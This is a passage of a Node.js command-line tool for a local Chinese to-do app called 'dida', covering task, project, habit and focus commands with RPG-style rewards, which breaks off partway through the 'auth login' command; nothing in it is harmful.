#!/usr/bin/env node
'use strict';
/**
 * dida —— 滴答清单 · 个人版 命令行工具
 * 在终端里管理本地任务与清单，也可供 AI Agent 调用。
 * 数据直接读写 data/store.json，无需启动服务；服务在跑时同样有效。
 */
const path = require('path');
const fs = require('fs');
const os = require('os');
const core = require('../lib/core.cjs');
const store = require('../lib/store.cjs');
const rpg = require('../lib/rpg.cjs');
const shop = require('../lib/shop.cjs');
const review = require('../lib/review.cjs');
const achievements = require('../lib/achievements.cjs');
const D = require('../lib/date.cjs');

const VERSION = require('../package.json').version;
const ROOT = path.join(__dirname, '..');

/* ------------------------------ 输出helpers ------------------------------ */
// Windows 上老 console 不支持 ANSI，颜色码会被打成 X。
// 只有在真正支持颜色的终端（Windows Terminal / VSCode / 现代 conhost / *nix）才上色。
const useColor = (() => {
  if (process.env.NO_COLOR != null) return false;
  if (process.env.FORCE_COLOR) return true;
  if (!process.stdout.isTTY) return false;
  try {
    if (typeof process.stdout.hasColors === 'function' && !process.stdout.hasColors()) return false;
  } catch (_) {
    return false;
  }
  if (process.platform === 'win32') {
    // Windows Terminal / VSCode 集成终端会设置这些变量
    if (process.env.WT_SESSION || process.env.TERM_PROGRAM || process.env.ANSICON) return true;
    // conhost 从 Win10 1511 起支持 VT，但要显式开启
    if (process.env.TERM && process.env.TERM.indexOf('256color') > -1) return true;
    // 其它情况（PowerShell 5.1 / cmd 老控制台）一律关掉，避免颜色码变成乱码
    return false;
  }
  return process.env.TERM !== 'dumb';
})();
const C = (n) => (s) => (useColor ? `\x1b[${n}m${s}\x1b[0m` : String(s));
const dim = C('2');
const bold = C('1');
const red = C('31');
const green = C('32');
const yellow = C('33');
const blue = C('34');
const cyan = C('36');
const gray = C('90');

let JSON_OUT = false;
let QUIET = false;

function out(s = '') {
  if (!QUIET) process.stdout.write(s + '\n');
}

function jsonOut(obj) {
  process.stdout.write(JSON.stringify(obj, null, 2) + '\n');
}

function fail(msg, code = 1) {
  if (JSON_OUT) jsonOut({ ok: false, error: msg });
  else process.stderr.write(red('✗ ') + msg + '\n');
  process.exit(code);
}

function ok(msg) {
  if (!QUIET) process.stdout.write(green('✓ ') + msg + '\n');
}

/* 中文按两个字符宽度对齐（emoji 也算两格） */
function w(s) {
  let n = 0;
  for (const ch of String(s)) {
    if (/[\u1100-\u115F\u2E80-\uA4CF\uAC00-\uD7A3\uF900-\uFAFF\uFE30-\uFE6F\uFF00-\uFF60\uFFE0-\uFFE6]/.test(ch)) n += 2;
    else if (/[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}\u{FE0F}\u{200D}]/u.test(ch)) n += 2;
    else n += 1;
  }
  return n;
}
function padEnd(s, len) {
  const d = len - w(stripAnsi(s));
  return d > 0 ? s + ' '.repeat(d) : s;
}

function stripAnsi(s) {
  return String(s).replace(/\x1b\[[0-9;]*m/g, '');
}

const PRIO_TXT = { 3: '高', 2: '中', 1: '低', 0: '—' };
const PRIO_COLOR = { 3: red, 2: yellow, 1: blue, 0: gray };

/* ------------------------------ 参数解析 ------------------------------ */
function parseArgs(argv) {
  const args = { _: [], flags: {} };
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    if (a.startsWith('--')) {
      const key = a.slice(2);
      const eq = key.indexOf('=');
      if (eq > -1) {
        args.flags[key.slice(0, eq)] = key.slice(eq + 1);
      } else {
        const next = argv[i + 1];
        if (next !== undefined && !next.startsWith('--')) {
          args.flags[key] = next;
          i++;
        } else {
          args.flags[key] = true;
        }
      }
    } else if (a === '-p' || a === '-d' || a === '-t') {
      const map = { '-p': 'project', '-d': 'due', '-t': 'tag' };
      const next = argv[i + 1];
      if (next !== undefined && !next.startsWith('-')) {
        args.flags[map[a]] = next;
        i++;
      }
    } else {
      args._.push(a);
    }
  }
  return args;
}

/* ------------------------------ 状态读写 ------------------------------ */
// 保存前拿「读出来的快照」做差异比对，把任务完成 / 习惯达标 / 番茄折算成 RPG 奖励
let LAST_LOADED = null;

function load() {
  const st = store.readStore();
  // 深拷贝一份快照：业务操作会就地改 st，比对必须拿改之前的副本
  LAST_LOADED = JSON.parse(JSON.stringify(st));
  return st;
}

async function save(st) {
  if (LAST_LOADED) rpg.reconcile(LAST_LOADED, st);
  const fresh = achievements.check(st);
  await store.writeStore(st);
  LAST_LOADED = null;
  if (fresh.length && !JSON_OUT) {
    for (const a of fresh) ok(`${a.emoji} 解锁成就：${a.name} —— ${a.desc}`);
  }
}

/* ------------------------------ 日期解析 ------------------------------ */
// 复用前端的自然语言解析（Windows 下 import() 必须用 file:// URL）
let NLP_MOD = null;
async function getNlp() {
  if (NLP_MOD) return NLP_MOD;
  const { pathToFileURL } = require('url');
  NLP_MOD = await import(pathToFileURL(path.join(ROOT, 'public/js/nlp.js')).href);
  return NLP_MOD;
}

async function parseDue(input) {
  if (!input) return { dueDate: null, allDay: true };
  const s = String(input).trim();
  // 纯数字：时间戳或相对天数
  if (/^\d{10,13}$/.test(s)) {
    const ts = s.length === 10 ? Number(s) * 1000 : Number(s);
    const d = new Date(ts);
    return { dueDate: ts, allDay: d.getHours() === 0 && d.getMinutes() === 0 };
  }
  if (/^\+\d+$/.test(s)) {
    const d = D.addDays(D.startOfDay(), Number(s.slice(1)));
    return { dueDate: d.getTime(), allDay: true };
  }
  try {
    const nlp = await getNlp();
    const r = nlp.parseQuickAdd(s);
    if (r.dueDate) return { dueDate: r.dueDate, allDay: r.allDay };
  } catch (_) {}
  const t = Date.parse(s);
  if (!Number.isNaN(t)) return { dueDate: t, allDay: true };
  throw new Error(`看不懂日期「${s}」，试试：明天 / 明天下午3点 / 下周三 / 11月12日 / 2026-11-12`);
}

function parsePriority(v) {
  if (v == null) return null;
  const s = String(v).trim().toLowerCase();
  if (/^(高|high|h|3|!{3}|紧急)$/.test(s)) return 3;
  if (/^(中|medium|m|2|!!)$/.test(s)) return 2;
  if (/^(低|low|l|1|!)$/.test(s)) return 1;
  if (/^(无|none|0|-)$/.test(s)) return 0;
  throw new Error(`优先级只能是 高/中/低/无（或 high/medium/low/none），收到「${v}」`);
}

/* ------------------------------ 展示 ------------------------------ */
function projectLabel(st, projectId) {
  const p = st.projects.find((x) => x.id === projectId);
  if (!p) return '';
  return p.isInbox ? '收集箱' : p.name;
}

/* 终端可用宽度（列数），拿不到就当 80 */
function termCols() {
  const n = Number(process.stdout.columns || process.env.COLUMNS || 0);
  return Number.isFinite(n) && n >= 40 ? n : 80;
}

/** 按显示宽度截断，超出加 … */
function cut(s, max) {
  if (w(s) <= max) return s;
  let out = '';
  let n = 0;
  for (const ch of String(s)) {
    const cw = /[\u1100-\u115F\u2E80-\uA4CF\uAC00-\uD7A3\uF900-\uFAFF\uFE30-\uFE6F\uFF00-\uFF60\uFFE0-\uFFE6]/.test(ch) || /[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}\u{FE0F}\u{200D}]/u.test(ch) ? 2 : 1;
    if (n + cw > max - 1) break;
    out += ch;
    n += cw;
  }
  return out + '…';
}

function taskLine(st, t) {
  const done = t.status === 2;
  const box = done ? green('✓') : '○';
  const prio = t.priority ? PRIO_COLOR[t.priority](PRIO_TXT[t.priority]) : gray('·');
  const due = t.dueDate ? D.fmtDue(t.dueDate, t.allDay) : '';
  const overdue = t.dueDate && !done && t.dueDate < D.startOfDay().getTime();
  const dueTxt = due ? (overdue ? red(due) : cyan(due)) : '';
  const tags = (t.tags || []).length ? dim('#' + t.tags.join(' #')) : '';

  // 右侧固定部分宽度：日期 + 清单 + 标签 + id
  const rightRaw = [due, (tags ? '#' + t.tags.join(' #') : ''), t.id].filter(Boolean).join('  ');
  const reserve = w(rightRaw) + 6;
  const titleMax = Math.max(16, Math.min(44, termCols() - reserve - 8));
  const shortTitle = cut(t.title, titleMax);
  const padded = shortTitle + ' '.repeat(Math.max(0, titleMax - w(shortTitle)));
  const title = done ? dim(padded) : padded;

  let line = `  ${box} ${prio} ${title}`;
  if (dueTxt) line += ` ${dueTxt}`;
  if (tags) line += '  ' + tags;
  line += '  ' + gray(t.id);
  return line;
}

function printTaskList(st, list, opts = {}) {
  if (!list.length) {
    out(dim(opts.empty || '没有任务'));
    return;
  }
  // 按清单分组显示（任务来自多个清单时）
  const multi = new Set(list.map((t) => t.projectId)).size > 1 && !opts.noGroup;
  if (multi) {
    const byProj = new Map();
    for (const t of list) {
      if (!byProj.has(t.projectId)) byProj.set(t.projectId, []);
      byProj.get(t.projectId).push(t);
    }
    for (const [pid, arr] of byProj) {
      out(bold(' ' + projectLabel(st, pid)) + dim(`  ${arr.length}`));
      for (const t of arr) out(taskLine(st, t));
      out('');
    }
  } else {
    for (const t of list) out(taskLine(st, t));
  }
}

/* ------------------------------ 命令实现 ------------------------------ */
const HELP = `
${bold('dida')} —— 滴答清单 · 个人版命令行工具  ${dim('v' + VERSION)}

${bold('用法')}
  dida <命令> [参数] [--json]

${bold('任务')}
  dida task list                     列出未完成任务
  dida task list --all               含已完成
  dida task add "明天下午3点 开会 #工作 !!"     用自然语言快速添加
  dida task add --title 写周报 --project 工作 --due 明天 --priority 高
  dida task update <任务> [--title|--due|--priority|--project|--note]
  dida task complete <任务>          完成任务（<任务> 可为 ID 或标题）
  dida task uncomplete <任务>        取消完成
  dida task delete <任务> [--purge]  删除（--purge 永久删除）
  dida task restore <任务>           从垃圾桶恢复
  dida task show <任务>              查看详情

${bold('清单')}
  dida project list                  列出所有清单
  dida project add <名称> [--color #4772FA]
  dida project remove <清单>

${bold('视图')}
  dida today                         今天要做的
  dida week                          最近 7 天
  dida overdue                       已逾期
  dida inbox                         收集箱
  dida search <关键词>               搜索任务

${bold('习惯 / 专注 / 倒数日')}
  dida habit list                    习惯与今日进度
  dida habit check <习惯> [--date 2026-11-10] [--value 3]
  dida habit uncheck <习惯> [--date ...]
  dida focus list [--days 7]         专注记录
  dida focus add --minutes 25 [--task <任务>]
  dida countdown list                倒数日

${bold('RPG')}
  dida player                        角色状态：等级 / 经验 / 血量 / 金币
  dida player events [--limit 10]    最近的结算流水
  dida shop [--type weapon] [--owned] [--all]   装备商店 / 已拥有
  dida buy <key或名称>               买一件装备
  dida equip                         查看当前装备
  dida equip <槽位> [key或名称|none]   换装 / 卸下（槽位可用中文：武器 护甲 头盔 副手 背饰 饰装 头饰 眼镜）
  dida pet                           宠物与坐骑一览
  dida pet buy <名称|key>             领养宠物（15 金币）
  dida pet feed <名称|key>            喂养为坐骑（30 金币）
  dida pet ride [名称|key|none]       骑乘 / 下马
  dida reward                        奖励清单（金币能换什么）
  dida reward add <名称> --price 20   添加奖励，可加 --note / --emoji
  dida reward buy <名称>              花金币兑换
  dida reward rm <名称>               删除奖励
  dida review [--period week|lastWeek|days:7] [--md]   周期回顾（--md 输出 markdown）
  dida achievements                  成就进度（别名 badge）

${bold('其他')}
  dida auth status                   查看数据文件与服务状态
  dida auth login                    启动本地服务并打开界面
  dida server status | start         服务状态 / 启动
  dida backup list | restore <文件>   备份列表 / 恢复
  dida export [文件]                 导出 JSON
  dida --version                     版本
  --json                            以 JSON 输出（供程序/Agent 使用）
  --quiet                            静默模式

${dim('提示：<任务> 支持任务 ID、标题精确匹配或标题片段；<清单> 支持 ID 或名称。')}
`;

async function cmdTask(args) {
  const st = load();
  const sub = args._[1] || 'list';
  const projectKey = args.flags.project;
  const proj = projectKey ? core.resolveProject(st, projectKey) : null;
  if (projectKey && !proj) fail(`找不到清单「${projectKey}」，用 dida project list 看看`);

  if (sub === 'list' || sub === 'ls') {
    let list = core.rootTasks(st, !!args.flags.all);
    if (proj) list = list.filter((t) => t.projectId === proj.id);
    if (args.flags.done) list = list.filter((t) => t.status === 2);
    if (args.flags.priority) {
      const p = parsePriority(args.flags.priority);
      list = list.filter((t) => (t.priority || 0) === p);
    }
    list.sort((a, b) => (a.dueDate || 9e15) - (b.dueDate || 9e15) || (b.priority || 0) - (a.priority || 0));
    if (JSON_OUT) return jsonOut(list.map(summarize));
    out(bold(`任务 ${list.length} 个`) + (proj ? dim(' · ' + projectLabel(st, proj.id)) : ''));
    printTaskList(st, list);
    return;
  }

  if (sub === 'add' || sub === 'create' || sub === 'new') {
    const raw = args._.slice(2).join(' ').trim();
    let partial = {};
    if (args.flags.title) {
      partial.title = String(args.flags.title);
    } else if (raw) {
      // 自然语言：解析时间/优先级/标签
      let txt = raw;
      try {
        const nlp = await getNlp();
        const r = nlp.parseQuickAdd(raw);
        txt = r.title || raw;
        if (r.dueDate) {
          partial.dueDate = r.dueDate;
          partial.allDay = r.allDay;
        }
        if (r.priority) partial.priority = r.priority;
        if (r.tags && r.tags.length) partial.tags = r.tags;
        if (r.repeat) partial.repeat = r.repeat;
        if (r.projectName) partial._projectName = r.projectName;
      } catch (_) {}
      partial.title = txt;
    } else {
      fail('要写任务内容，例如：dida task add "明天下午3点 开会 #工作"');
    }
    // 显式参数覆盖自然语言结果
    if (args.flags.due) Object.assign(partial, await parseDue(args.flags.due));
    if (args.flags.priority) partial.priority = parsePriority(args.flags.priority);
    if (args.flags.note || args.flags.content) partial.content = String(args.flags.note || args.flags.content);
    if (proj) partial.projectId = proj.id;
    else if (args.flags.inbox) partial.projectId = (st.projects.find((p) => p.isInbox) || {}).id;
    else if (partial._projectName) {
      const p = core.resolveProject(st, partial._projectName);
      if (p) partial.projectId = p.id;
    }
    delete partial._projectName;
    if (args.flags.tag) {
      const tags = String(args.flags.tag).split(/[,，\s]+/).filter(Boolean).map((x) => x.replace(/^#/, ''));
      partial.tags = Array.from(new Set([...(partial.tags || []), ...tags]));
    }
    if (args.flags.repeat) partial.repeat = parseRepeat(String(args.flags.repeat));

    partial.title = String(partial.title || '').trim();
    if (!partial.title) fail('任务标题不能为空');
    const t = core.addTask(st, partial);
    for (const tag of t.tags || []) core.addTag(st, tag);
    await save(st);
    if (JSON_OUT) return jsonOut(summarize(t));
    ok(`已添加：${t.title}`);
    const extras = [projectLabel(st, t.projectId)];
    if (t.dueDate) extras.push(D.fmtDue(t.dueDate, t.allDay));
    if (t.priority) extras.push(PRIO_TXT[t.priority] + '优先级');
    if ((t.tags || []).length) extras.push(t.tags.map((x) => '#' + x).join(' '));
    out(gray('  ' + extras.join('  ·  ') + '  ·  ' + t.id));
    return;
  }

  if (sub === 'complete' || sub === 'done') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定任务，例如：dida task complete <任务ID或标题>');
    const t = core.findTask(st, key, projectKey);
    if (!t) fail(`找不到任务「${key}」`);
    const r = core.completeTask(st, t.id);
    await save(st);
    if (JSON_OUT) return jsonOut(Object.assign(summarize(t), { alreadyDone: r.alreadyDone }));
    if (r.alreadyDone) out(dim(`已经是完成状态：${t.title}`));
    else ok(`已完成：${t.title}`);
    return;
  }

  if (sub === 'uncomplete' || sub === 'undone') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定任务');
    const t = core.findTask(st, key, projectKey);
    if (!t) fail(`找不到任务「${key}」`);
    core.uncompleteTask(st, t.id);
    await save(st);
    if (JSON_OUT) return jsonOut(summarize(t));
    ok(`已取消完成：${t.title}`);
    return;
  }

  if (sub === 'delete' || sub === 'rm' || sub === 'remove') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定任务');
    const t = core.findTask(st, key, projectKey, { includeDeleted: !!args.flags.purge });
    if (!t) fail(`找不到任务「${key}」`);
    if (args.flags.purge) {
      core.purgeTask(st, t.id);
      await save(st);
      if (JSON_OUT) return jsonOut({ ok: true, purged: t.id });
      ok(`已永久删除：${t.title}`);
    } else {
      core.deleteTask(st, t.id);
      await save(st);
      if (JSON_OUT) return jsonOut({ ok: true, deleted: t.id });
      ok(`已移入垃圾桶：${t.title}` + dim('（dida task restore 可恢复）'));
    }
    return;
  }

  if (sub === 'restore') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定任务');
    const t = core.findTask(st, key, projectKey, { includeDeleted: true });
    if (!t) fail(`找不到任务「${key}」`);
    core.restoreTask(st, t.id);
    await save(st);
    if (JSON_OUT) return jsonOut(summarize(t));
    ok(`已恢复：${t.title}`);
    return;
  }

  if (sub === 'update' || sub === 'edit') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定任务');
    const t = core.findTask(st, key, projectKey);
    if (!t) fail(`找不到任务「${key}」`);
    const patch = {};
    if (args.flags.title) patch.title = String(args.flags.title);
    if (args.flags.due !== undefined) Object.assign(patch, await parseDue(args.flags.due === true ? '' : args.flags.due));
    if (args.flags.priority) patch.priority = parsePriority(args.flags.priority);
    if (args.flags.note !== undefined) patch.content = String(args.flags.note === true ? '' : args.flags.note);
    if (args.flags.project) {
      const p = core.resolveProject(st, args.flags.project);
      if (!p) fail(`找不到清单「${args.flags.project}」`);
      patch.projectId = p.id;
      patch.sortOrder = core.nextSortOrder(st, p.id);
    }
    if (args.flags.tag) {
      patch.tags = String(args.flags.tag).split(/[,，\s]+/).filter(Boolean).map((x) => x.replace(/^#/, ''));
      for (const g of patch.tags) core.addTag(st, g);
    }
    if (!Object.keys(patch).length) fail('没有要改的内容，试试 --title / --due / --priority / --project / --note / --tag');
    core.updateTask(st, t.id, patch);
    await save(st);
    if (JSON_OUT) return jsonOut(summarize(t));
    ok(`已更新：${t.title}`);
    return;
  }

  if (sub === 'show' || sub === 'info') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定任务');
    const t = core.findTask(st, key, projectKey);
    if (!t) fail(`找不到任务「${key}」`);
    if (JSON_OUT) return jsonOut(summarize(t, true));
    out(bold(t.title));
    out(`  ${dim('ID')}        ${t.id}`);
    out(`  ${dim('清单')}      ${projectLabel(st, t.projectId)}`);
    out(`  ${dim('状态')}      ${t.status === 2 ? green('已完成') : '未完成'}`);
    out(`  ${dim('优先级')}    ${PRIO_COLOR[t.priority || 0](PRIO_TXT[t.priority || 0])}`);
    if (t.dueDate) out(`  ${dim('日期')}      ${D.fmtDateTime(t.dueDate)}${t.allDay ? dim('（全天）') : ''}`);
    if ((t.tags || []).length) out(`  ${dim('标签')}      ${t.tags.map((x) => '#' + x).join(' ')}`);
    if (t.repeat) out(`  ${dim('重复')}      ${JSON.stringify(t.repeat)}`);
    if (t.content) out(`  ${dim('备注')}      ${t.content.replace(/\n/g, '\n            ')}`);
    if (t.completedTime) out(`  ${dim('完成于')}    ${D.fmtDateTime(t.completedTime)}`);
    const kids = st.tasks.filter((x) => x.parentId === t.id && !x.deleted);
    if (kids.length) {
      out(`  ${dim('子任务')}    ${kids.filter((k) => k.status === 2).length}/${kids.length}`);
      for (const k of kids) out(`    ${k.status === 2 ? green('✓') : '○'} ${k.title}`);
    }
    if (t.status !== 2) {
      const proj = st.projects.find((p) => p.id === t.projectId);
      const weight = Number(proj && proj.xpWeight) || 1;
      const rw = rpg.taskReward(t, { subtasks: kids.length, weight });
      const extra = [];
      if (rw.complexity) extra.push(`难度 +${rw.complexity}`);
      if (weight !== 1) extra.push(`清单 ${weight}x`);
      out(`  ${dim('完成可得')}  ${yellow(`+${rw.xp} XP`)} · ${yellow(`+${rw.gold} 金币`)}${extra.length ? dim('（' + extra.join(' · ') + '）') : ''}`);
    }
    return;
  }

  fail(`未知子命令 task ${sub}，用 dida --help 看看`);
}

function parseRepeat(s) {
  const x = s.trim();
  if (/^(每天|daily)$/i.test(x)) return { freq: 'DAILY', interval: 1 };
  if (/^(工作日|weekday)$/i.test(x)) return { freq: 'WEEKDAY' };
  if (/^(每周|weekly)$/i.test(x)) return { freq: 'WEEKLY', interval: 1 };
  if (/^(每月|monthly)$/i.test(x)) return { freq: 'MONTHLY', interval: 1 };
  if (/^(每年|yearly)$/i.test(x)) return { freq: 'YEARLY', interval: 1 };
  const m = x.match(/^每周([一二三四五六日天])$/);
  if (m) return { freq: 'WEEKLY', byDay: ['日一二三四五六'.indexOf(m[1] === '天' ? '日' : m[1])] };
  throw new Error(`看不懂重复规则「${s}」，试试：每天 / 工作日 / 每周 / 每周三 / 每月 / 每年`);
}

function summarize(t, full = false) {
  const o = {
    id: t.id,
    title: t.title,
    projectId: t.projectId,
    status: t.status === 2 ? 'completed' : 'open',
    priority: t.priority || 0,
    dueDate: t.dueDate ? new Date(t.dueDate).toISOString() : null,
    due: t.dueDate ? D.fmtDue(t.dueDate, t.allDay) : null,
    allDay: !!t.allDay,
    tags: t.tags || []
  };
  if (full) {
    Object.assign(o, {
      content: t.content || '',
      repeat: t.repeat || null,
      createdTime: t.createdTime ? new Date(t.createdTime).toISOString() : null,
      completedTime: t.completedTime ? new Date(t.completedTime).toISOString() : null,
      parentId: t.parentId || null,
      pinned: !!t.pinnedTime
    });
  }
  return o;
}

async function cmdProject(args) {
  const st = load();
  const sub = args._[1] || 'list';
  if (sub === 'list' || sub === 'ls') {
    const list = core.projects(st);
    const counts = new Map();
    for (const t of core.rootTasks(st)) counts.set(t.projectId, (counts.get(t.projectId) || 0) + 1);
    if (JSON_OUT) return jsonOut(list.map((p) => ({ id: p.id, name: p.name, inbox: !!p.isInbox, open: counts.get(p.id) || 0 })));
    out(bold(`清单 ${list.length} 个`));
    for (const p of list) {
      const n = counts.get(p.id) || 0;
      out(`  ${p.isInbox ? cyan('◉') : '•'} ${padEnd(p.name, Math.max(0, 24 - w(p.name)))} ${gray(p.id)}  ${n ? n + ' 个待办' : dim('空')}`);
    }
    return;
  }
  if (sub === 'add' || sub === 'create') {
    const name = args._.slice(2).join(' ').trim();
    if (!name) fail('要给清单起个名字，例如：dida project add 读书');
    if (st.projects.some((p) => core.stripEmoji(p.name) === name)) fail(`清单「${name}」已存在`);
    const p = core.addProject(st, name, args.flags.color ? String(args.flags.color) : undefined);
    await save(st);
    if (JSON_OUT) return jsonOut({ id: p.id, name: p.name });
    ok(`已创建清单：${p.name}` + dim('  ' + p.id));
    return;
  }
  if (sub === 'remove' || sub === 'rm' || sub === 'delete') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定清单');
    const p = core.resolveProject(st, key);
    if (!p) fail(`找不到清单「${key}」`);
    if (!args.flags.yes) fail(`删除清单会同时删除其中任务，确认请加 --yes`, 2);
    const r = core.removeProject(st, p.id);
    await save(st);
    if (JSON_OUT) return jsonOut({ removed: r.project.id, tasks: r.deletedTasks });
    ok(`已删除清单：${r.project.name}` + dim(`（其中 ${r.deletedTasks} 个任务已移入垃圾桶）`));
    return;
  }
  fail(`未知子命令 project ${sub}`);
}

async function cmdHabit(args) {
  const st = load();
  const sub = args._[1] || 'list';
  const todayKey = D.dayKey();
  if (sub === 'list' || sub === 'ls') {
    const list = st.habits.filter((h) => !h.archived);
    if (!list.length) {
      out(dim('还没有习惯，去界面里建一个吧'));
      return;
    }
    if (JSON_OUT) return jsonOut(list.map((h) => ({ id: h.id, name: h.name, goal: h.goal, unit: h.unit, today: core.habitValue(h, todayKey) })));
    out(bold(`习惯 ${list.length} 个`) + dim('  ' + todayKey));
    for (const h of list) {
      const v = core.habitValue(h, todayKey);
      const done = v >= (h.goal || 1);
      out(`  ${done ? green('✓') : '○'} ${h.icon || ''} ${padEnd(h.name, Math.max(0, 20 - w(h.name)))} ${v}/${h.goal || 1} ${h.unit || ''}  ${gray(h.id)}`);
    }
    return;
  }
  if (sub === 'check' || sub === 'done') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定习惯，例如：dida habit check 喝水');
    const h = core.resolveHabit(st, key);
    if (!h) fail(`找不到习惯「${key}」`);
    const date = args.flags.date ? new Date(String(args.flags.date) + 'T12:00:00') : new Date();
    if (Number.isNaN(date.getTime())) fail(`看不懂日期「${args.flags.date}」`);
    const val = args.flags.value != null ? Number(args.flags.value) : null;
    const r = core.checkIn(st, h.id, date, val);
    await save(st);
    if (JSON_OUT) return jsonOut({ id: h.id, name: h.name, date: r.date, value: r.value, goal: r.goal, done: r.done });
    ok(`${h.name} ${r.date}：${r.value}/${r.goal} ${h.unit || ''}` + (r.done ? green(' 已完成') : ''));
    return;
  }
  if (sub === 'uncheck' || sub === 'undo') {
    const key = args._.slice(2).join(' ').trim();
    if (!key) fail('要指定习惯');
    const h = core.resolveHabit(st, key);
    if (!h) fail(`找不到习惯「${key}」`);
    const date = args.flags.date ? new Date(String(args.flags.date) + 'T12:00:00') : new Date();
    const k = D.dayKey(date);
    h.records = h.records || {};
    delete h.records[k];
    await save(st);
    if (JSON_OUT) return jsonOut({ id: h.id, name: h.name, date: k, value: 0 });
    ok(`已取消打卡：${h.name} ${k}`);
    return;
  }
  fail(`未知子命令 habit ${sub}`);
}

async function cmdFocus(args) {
  const st = load();
  const sub = args._[1] || 'list';
  if (sub === 'list' || sub === 'ls') {
    const days = Number(args.flags.days || 7);
    const from = D.startOfDay(D.addDays(new Date(), -(days - 1))).getTime();
    const list = (st.pomodoros || []).filter((p) => p.startTime >= from).sort((a, b) => b.startTime - a.startTime);
    const total = list.reduce((n, p) => n + (p.duration || 25), 0);
    if (JSON_OUT) return jsonOut({ count: list.length, minutes: total, records: list.map((p) => ({ id: p.id, time: new Date(p.startTime).toISOString(), minutes: p.duration, taskId: p.taskId || null })) });
    out(bold(`最近 ${days} 天专注 ${list.length} 次`) + dim(`  共 ${total} 分钟`));
    for (const p of list) {
      const t = p.taskId ? st.tasks.find((x) => x.id === p.taskId) : null;
      out(`  ${gray(D.fmtDateTime(p.startTime))}  ${padEnd(p.duration + ' 分钟', 8)}  ${t ? t.title : dim('未关联任务')}`);
    }
    return;
  }
  if (sub === 'add' || sub === 'log') {
    const minutes = Number(args.flags.minutes || args.flags.m || 25);
    if (!Number.isFinite(minutes) || minutes <= 0) fail('--minutes 要是正数');
    const rec = { duration: minutes, type: 'focus', completed: true };
    if (args.flags.task) {
      const t = core.findTask(st, String(args.flags.task));
      if (!t) fail(`找不到任务「${args.flags.task}」`);
      rec.taskId = t.id;
      rec.projectId = t.projectId;
    }
    const p = core.addPomodoro(st, rec);
    await save(st);
    if (JSON_OUT) return jsonOut({ id: p.id, minutes });
    ok(`已记录专注 ${minutes} 分钟`);
    return;
  }
  fail(`未知子命令 focus ${sub}`);
}

async function cmdCountdown(args) {
  const st = load();
  const list = (st.countdowns || []).slice();
  if (!list.length) {
    out(dim('还没有倒数日，去界面里建一个吧'));
    return;
  }
  if (JSON_OUT) return jsonOut(list);
  out(bold(`倒数日 ${list.length} 个`));
  for (const c of list) {
    const target = c.date || c.targetDate || c.dueDate;
    const diff = target ? D.daysBetween(new Date(), new Date(target)) : null;
    out(`  ${padEnd(c.name || c.title || '未命名', 20)} ${target ? gray(String(target).slice(0, 10)) : ''} ${diff != null ? cyan(diff >= 0 ? `还有 ${diff} 天` : `已过 ${-diff} 天`) : ''}`);
  }
}

async function cmdViews(args) {
  const st = load();
  const which = args._[0];
  let list = [];
  let empty = '没有任务';
  if (which === 'today') {
    const end = D.endOfDay().getTime();
    list = core.rootTasks(st).filter((t) => t.dueDate && t.dueDate <= end);
  } else if (which === 'week') {
    const start = D.startOfDay().getTime();
    const end = D.endOfDay(D.addDays(new Date(), 6)).getTime();
    list = core.rootTasks(st).filter((t) => t.dueDate && t.dueDate >= start && t.dueDate <= end);
  } else if (which === 'overdue') {
    const start = D.startOfDay().getTime();
    list = core.rootTasks(st).filter((t) => t.dueDate && t.dueDate < start);
    empty = '没有逾期任务，很棒';
  } else if (which === 'inbox') {
    const inbox = st.projects.find((p) => p.isInbox);
    list = core.rootTasks(st).filter((t) => t.projectId === (inbox && inbox.id));
  }
  list.sort((a, b) => (a.dueDate || 9e15) - (b.dueDate || 9e15) || (b.priority || 0) - (a.priority || 0));
  if (JSON_OUT) return jsonOut(list.map((t) => summarize(t)));
  const label = { today: '今天', week: '最近 7 天', overdue: '已逾期', inbox: '收集箱' }[which];
  out(bold(`${label} ${list.length} 个`));
  printTaskList(st, list, { empty });
}

async function cmdSearch(args) {
  const st = load();
  const kw = args._.slice(1).join(' ').trim();
  if (!kw) fail('要搜索什么？例如：dida search 周报');
  const k = kw.toLowerCase();
  // 清单名命中的话，把该清单下的任务一起返回
  const hitProjects = core.projects(st).filter((p) => core.stripEmoji(p.name).toLowerCase().includes(k) || p.name.toLowerCase().includes(k));
  const hitPids = new Set(hitProjects.map((p) => p.id));
  const list = st.tasks.filter(
    (t) =>
      !t.deleted &&
      (String(t.title || '').toLowerCase().includes(k) ||
        String(t.content || '').toLowerCase().includes(k) ||
        (t.tags || []).some((g) => g.toLowerCase().includes(k)) ||
        hitPids.has(t.projectId))
  );
  if (JSON_OUT) return jsonOut(list.map((t) => summarize(t)));
  out(bold(`搜索「${kw}」 ${list.length} 个结果`) + (hitProjects.length ? dim('（命中清单：' + hitProjects.map((p) => p.name).join('、') + '）') : ''));
  printTaskList(st, list, { empty: '没有匹配的任务' });
}

async function cmdAuth(args) {
  const sub = args._[1] || 'status';
  const port = store.readPort();
  const alive = await ping(port);
  if (sub === 'status') {
    const st = load();
    const info = {
      dataFile: store.STORE_FILE,
      exists: fs.existsSync(store.STORE_FILE),
      rev: st.rev,
      updatedAt: new Date(st.updatedAt).toISOString(),
      tasks: st.tasks.filter((t) => !t.deleted).length,
      projects: st.projects.length,
      server: alive ? `http://127.0.0.1:${port}/` : '未运行'
    };
    if (JSON_OUT) return jsonOut(info);
    out(bold('dida · 本地版'));
    out(`  ${dim('数据文件')}  ${info.dataFile}${info.exists ? '' : red('（不存在）')}`);
    out(`  ${dim('修订号')}    ${info.rev}`);
    out(`  ${dim('更新时间')}  ${D.fmtDateTime(st.updatedAt)}`);
    out(`  ${dim('任务')}      ${info.tasks} 个（含已完成）`);
    out(`  ${dim('清单')}      ${info.projects} 个`);
    out(`  ${dim('本地服务')}  ${alive ? green(info.server) : dim('未运行（CLI 仍可直接读写数据）')}`);
    out('');
    out(dim('本地版不需要登录授权，数据只存在这台电脑上。'));
    return;
  }
  if (sub === 'login') {
    if (alive) {
